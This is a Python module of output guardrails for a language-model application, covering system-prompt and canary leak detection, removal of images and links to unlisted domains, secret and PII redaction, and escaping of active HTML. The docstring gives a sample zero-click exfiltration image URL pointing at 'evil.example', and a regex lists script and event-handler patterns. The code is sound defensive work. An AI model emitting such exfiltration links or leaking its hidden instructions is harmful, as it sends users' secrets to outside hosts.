"""Output guardrails: checks on what the model produced, before anyone renders or runs it.

Covers OWASP LLM08 (hidden context exposure), LLM02 (sensitive information disclosure) and
LLM10 (improper output handling):

* **Canary and system-prompt leakage.** Secrets planted in the hidden context are tokens
  that must never appear in output, and long verbatim runs of the system prompt are caught
  by word shingles, so a paraphrase-free dump is blocked even without a canary.
* **Zero-click exfiltration.** A markdown image is fetched by the client as soon as the
  answer renders, so `![](https://evil.example/?d=<secret>)` leaks data with no click.
  Images and links to domains outside the allowlist are removed.
* **Secrets and PII** are redacted with the same pipeline as traces.
* **Active content.** Model output is untrusted input to whatever renders it: script tags,
  `javascript:` URLs and event handlers are reported, and `render_html` escapes everything.
"""

from __future__ import annotations

import html
import re
from collections.abc import Iterable
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from docvault_guard.credentials import redact_secrets
from docvault_guard.pii import PIIRedactor

_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_MD_LINK = re.compile(r"(?<!!)\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_HTML_IMG = re.compile(r"<img\b[^>]*\bsrc\s*=\s*[\"']?([^\"'\s>]+)[^>]*>", re.I)
_RAW_URL = re.compile(r"\bhttps?://[^\s<>()\[\]\"']+")
_ACTIVE = re.compile(
    r"<\s*script\b|javascript\s*:|\bon(?:error|load|click|mouseover|focus)\s*=|<\s*iframe\b|"
    r"<\s*object\b|<\s*embed\b|data:text/html",
    re.I,
)


@dataclass(slots=True)
class OutputFinding:
    kind: str
    detail: str


@dataclass(slots=True)
class OutputVerdict:
    text: str
    blocked: bool = False
    findings: list[OutputFinding] = field(default_factory=list)

    @property
    def kinds(self) -> list[str]:
        return sorted({f.kind for f in self.findings})


def _host(url: str) -> str:
    try:
        return (urlsplit(url if "://" in url else f"https://{url}").hostname or "").lower()
    except ValueError:
        return ""


def host_allowed(url: str, allowed: Iterable[str]) -> bool:
    host = _host(url)
    return any(host == d or host.endswith(f".{d}") for d in allowed)


def _shingles(text: str, n: int) -> set[tuple[str, ...]]:
    words = re.findall(r"[a-z0-9]+", text.lower())
    return {tuple(words[i : i + n]) for i in range(len(words) - n + 1)}


class OutputGuard:
    def __init__(
        self,
        *,
        canaries: Iterable[str] = (),
        system_prompt: str | None = None,
        allowed_domains: Iterable[str] = ("docvault.example",),
        redactor: PIIRedactor | None = None,
        shingle: int = 8,
        leak_overlap: int = 2,
    ) -> None:
        self.canaries = [c for c in canaries if c]
        self.allowed = list(allowed_domains)
        self.redactor = redactor
        self.shingle = shingle
        self.leak_overlap = leak_overlap
        self._prompt_shingles = _shingles(system_prompt, shingle) if system_prompt else set()

    def check(self, text: str) -> OutputVerdict:
        v = OutputVerdict(text)
        squashed = re.sub(r"[\s\-_.]", "", text).lower()
        for c in self.canaries:
            if c.lower() in text.lower() or re.sub(r"[\s\-_.]", "", c).lower() in squashed:
                v.findings.append(OutputFinding("canary_leak", c[:4] + "..."))
                v.blocked = True
        if self._prompt_shingles:
            overlap = len(self._prompt_shingles & _shingles(text, self.shingle))
            if overlap >= self.leak_overlap:
                v.findings.append(OutputFinding("system_prompt_leak", f"{overlap} shingles"))
                v.blocked = True
        if v.blocked:
            v.text = "I can't share that."
            return v
        v.text = self._strip_exfil(v.text, v)
        v.text, kinds = redact_secrets(v.text)
        v.findings.extend(OutputFinding("secret", k) for k in kinds)
        if self.redactor is not None:
            red = self.redactor.redact(v.text)
            if red.spans:
                v.text = red.text
                v.findings.extend(OutputFinding("pii", s.entity) for s in red.spans)
        if _ACTIVE.search(v.text):
            v.findings.append(OutputFinding("active_content", _ACTIVE.search(v.text).group(0)))
            v.text = html.escape(v.text, quote=True)
        return v

    def _strip_exfil(self, text: str, v: OutputVerdict) -> str:
        def image(m: re.Match[str]) -> str:
            url = m.group(2)
            if host_allowed(url, self.allowed):
                return m.group(0)
            v.findings.append(OutputFinding("exfil_image", _host(url)))
            return f"[image removed: {_host(url) or 'unknown host'}]"

        def link(m: re.Match[str]) -> str:
            url = m.group(2)
            if host_allowed(url, self.allowed) or url.startswith("#"):
                return m.group(0)
            v.findings.append(OutputFinding("untrusted_link", _host(url)))
            return f"{m.group(1)} (link removed)"

        def html_img(m: re.Match[str]) -> str:
            if host_allowed(m.group(1), self.allowed):
                return m.group(0)
            v.findings.append(OutputFinding("exfil_image", _host(m.group(1))))
            return "[image removed]"

        def raw(m: re.Match[str]) -> str:
            url = m.group(0)
            if host_allowed(url, self.allowed):
                return url
            # A bare URL needs a click; only ones that carry data are removed.
            if "?" in url or len(url) > 120:
                v.findings.append(OutputFinding("untrusted_url", _host(url)))
                return f"[url removed: {_host(url)}]"
            return url

        text = _MD_IMAGE.sub(image, text)
        text = _HTML_IMG.sub(html_img, text)
        text = _MD_LINK.sub(link, text)
        return _RAW_URL.sub(raw, text)


def render_html(text: str) -> str:
    """Escape model output for an HTML context. Never insert model output as markup."""
    return html.escape(text, quote=True)
